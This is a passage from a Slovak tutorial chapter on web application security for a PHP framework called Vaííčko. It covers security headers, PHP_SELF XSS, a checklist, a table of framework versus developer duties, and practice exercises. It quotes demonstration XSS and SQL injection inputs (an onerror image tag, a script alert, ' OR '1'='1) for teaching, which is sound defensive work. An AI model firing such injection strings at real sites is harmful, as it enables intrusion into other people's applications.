| `Referrer-Policy: strict-origin-when-cross-origin` | Pri prechode odkazom na cudzí web sa mu pošle len doména vašej stránky, nie celá adresa s parametrami (tie môžu obsahovať napr. identifikátory alebo hľadané výrazy). |

Ak aplikácia beží cez HTTPS, framework navyše nastaví cookie session príznak `Secure`, takže ju prehliadač nikdy nepošle nešifrovaným
spojením.

### Údaje o adrese od klienta (`Host`, `PHP_SELF`)

Niektoré hodnoty v poli `$_SERVER` vyzerajú ako údaje servera, no v skutočnosti ich posiela prehliadač a útočník ich môže zmeniť:

- __`$_SERVER['PHP_SELF']`__ obsahuje aj časť adresy za názvom skriptu. Adresa `http://localhost/index.php/"><img src=x onerror=alert(1)>/x`
  vráti stránku aplikácie a `PHP_SELF` obsahuje útočníkov kód. Známa chyba `<form action="<?= $_SERVER['PHP_SELF'] ?>">` je preto XSS.
  Na adresu skriptu používajte `$_SERVER['SCRIPT_NAME']`, vo Vaííčku však adresy vytvárajte len cez `$link->url()` a `$link->asset()`.
- __Hlavička `Host`__ určuje názov servera v absolútnych adresách. Odkazy, ktoré opúšťajú aplikáciu (e-maily), preto vytvárajte s nastavenou
  premennou `APP_URL` v `.env` (pozri [Vytváranie URL adries](09-Vytváranie-URL-adries.md)).

## Kontrolný zoznam

- [ ] Všetky výpisy textov od používateľa sú ošetrené funkciou `e()` a skript `php tools/check-views.php` nič nenahlási.
- [ ] Stránka neobsahuje JavaScript ani štýly priamo v HTML. Ak používate CSP, v konzole prehliadača nie sú hlásenia o jej porušení
      a `contentSecurityPolicyReportOnly` je `false`.
- [ ] Všetky SQL dopyty používajú parametre, `orderBy` obsahuje len povolené hodnoty.
- [ ] Heslá sú uložené ako hash z `password_hash()`.
- [ ] Na serveri nie je vzorový používateľ _admin_/_admin_ ani iné účty so známym heslom.
- [ ] Verejné sú len kontroléry a akcie, ktoré verejné byť majú (pozri výpis `php tools/routes.php`). Metóda `authorize()` kontroluje
      aj vlastníka záznamu a rolu.
- [ ] Všetky vstupy sú validované na serveri, nie len v HTML formulári: najskôr typ (`getInt()`, `postString()`, nie pretypovanie `(int)`),
      potom formát a rozsah.
- [ ] `setFromRequest()` nastavuje len atribúty uvedené v `$fillable`, citlivé atribúty v zozname nie sú.
- [ ] Akcie meniace dáta sú dostupné len metódou _POST_, každý formulár s `method="post"` obsahuje `<?= $csrf->field() ?>` a každý
      `fetch()` meniaci dáta posiela hlavičku `X-CSRF-Token`. CSRF ochrana nie je vypnutá.
- [ ] Heslá k databáze sú v súbore `.env`, nie v kóde ani v gite.
- [ ] Nahrané súbory majú overený typ a náhodný názov (`storeSafely()`).
- [ ] Na serveri je v `.env` nastavené `APP_DEBUG=false` a `showSqlQuery` je `false`.
- [ ] Ak aplikácia posiela odkazy mimo seba (e-maily), je v `.env` nastavená adresa `APP_URL`.
- [ ] API vracia len údaje, ktoré klient potrebuje (pole zostavené v kontroléri alebo `$visible` v modeli), nie celé modely s osobnými
      údajmi, pozri [Tvorba Web API](28-Tvorba-Web-API.md#ktoré-údaje-poslať-klientovi).

## Čo robí framework a čo vy

| Oblasť | Čo zabezpečí Vaííčko | Čo musíte urobiť vy |
|---|---|---|
| XSS | Poskytuje funkciu `e()`, posiela hlavičku CSP (v šablóne v režime „len hlásenie“). | Ošetriť každý výpis v pohľadoch, nepoužívať `innerHTML` s dátami od používateľa, opraviť hlásenia CSP a zapnúť jej vynucovanie. |
| SQL injection | Metódy modelu podporujú parametre `?`, `orderBy` povolí len stĺpce tabuľky. | Hodnoty posielať ako parametre, zoradenie od používateľa prekladať podľa zoznamu povolených hodnôt. |
| Únik údajov cez API | Do JSON nikdy nezaradí atribúty s citlivým názvom (`password`, `heslo`, `token`, `secret`, `hash`...). | Posielať klientovi len vybrané údaje (pole v kontroléri alebo `$visible`). |
| Clickjacking, MIME sniffing | Posiela hlavičky `X-Frame-Options`, `X-Content-Type-Options` a `Referrer-Policy`. | – |
| Heslá | Vzorový autentifikátor overuje heslo cez `password_verify()`, po 5 zlých pokusoch prihlásenie na 5 minút zablokuje. | Pri registrácii ukladať len `password_hash()`. |
| Autorizácia | Volá `authorize()` pred každou akciou, predvolene povolí len prihlásených. | Povoliť verejné akcie, kontrolovať vlastníka záznamu a roly. |
| Mass assignment | `setFromRequest()` vyžaduje zoznam povolených atribútov. | Do `$fillable` nezaradiť citlivé atribúty. |
| CSRF | Kontroluje token pri každej žiadosti _POST_/_PUT_/_PATCH_/_DELETE_, poskytuje `$csrf->field()` a `csrfToken()`. | Meniť dáta len metódou _POST_, vložiť token do každého formulára a `fetch()`. |
| Nahrávanie súborov | `storeSafely()` overí typ a zvolí náhodný názov, `.htaccess` v `public/uploads` vypína PHP. | Ukladať súbory cez `storeSafely()`. |
| Heslá k DB | Načíta ich zo súboru `.env` (trieda `Env`). | Nedávať heslá do kódu ani do gitu. |
| Session fixation | Po prihlásení vygeneruje nový identifikátor session (`SessionAuthenticator`). | Pri vlastnej implementácii `IAuthenticator` volať `regenerateId()` po prihlásení. |
| Chybové hlásenia | Detaily zobrazí len pri `APP_DEBUG=true` v `.env`. | Na serveri nastaviť `APP_DEBUG=false`. |

## Zhrnutie

- Všetky vstupy od používateľa považujte za potenciálne škodlivé, aj keď prechádzajú cez váš vlastný formulár.
- Väčšina útokov vzniká, keď sa dáta dostanú do kontextu, kde sa vykonajú ako kód. Obranou je ošetrenie pri výpise (`e()`) a oddelenie dát od
  kódu (parametre v SQL dopytoch).
- O prístupe k akciám a záznamom rozhoduje vždy server, nie skryté tlačidlá v pohľade.
- Akcie meniace dáta prijímajte len metódou _POST_. CSRF token kontroluje framework, vy ho musíte vložiť do každého formulára a `fetch()`.
- Heslá patria do `.env`, nie do kódu a gitu.
- Pred odovzdaním prejdite kontrolný zoznam a vypnite zobrazovanie detailov chýb.

## Otázky a úlohy na precvičenie

1. Vo vzorovej aplikácii dočasne vypíšte text príspevku bez funkcie `e()` a uložte príspevok s textom `<b>tučné</b><script>alert('XSS')</script>`.
   Čo sa stane? Potom výpis opravte a porovnajte zdrojový kód stránky (Ctrl+U) pred a po oprave.
2. Vysvetlite, prečo zadanie textu `' OR '1'='1` do vyhľadávania zmení výsledok dopytu poskladaného z reťazcov, ale nezmení výsledok
   parametrizovaného dopytu.
3. Zapnite CSP v režime „len hlásenie“, prejdite všetky stránky svojej aplikácie a opravte všetky hlásenia v konzole. Potom pravidlá vynúťte.
4. Skontrolujte, že všetky formuláre vašej aplikácie, ktoré menia dáta, obsahujú `<?= $csrf->field() ?>`. Overte, že formulár s chýbajúcim
   alebo zmeneným tokenom (upravte ho vo vývojárskych nástrojoch v poli `_token`) skončí chybou 403.
5. Prejdite kontrolný zoznam na svojej semestrálnej práci a pri každej položke si poznačte, kde v kóde je splnená.
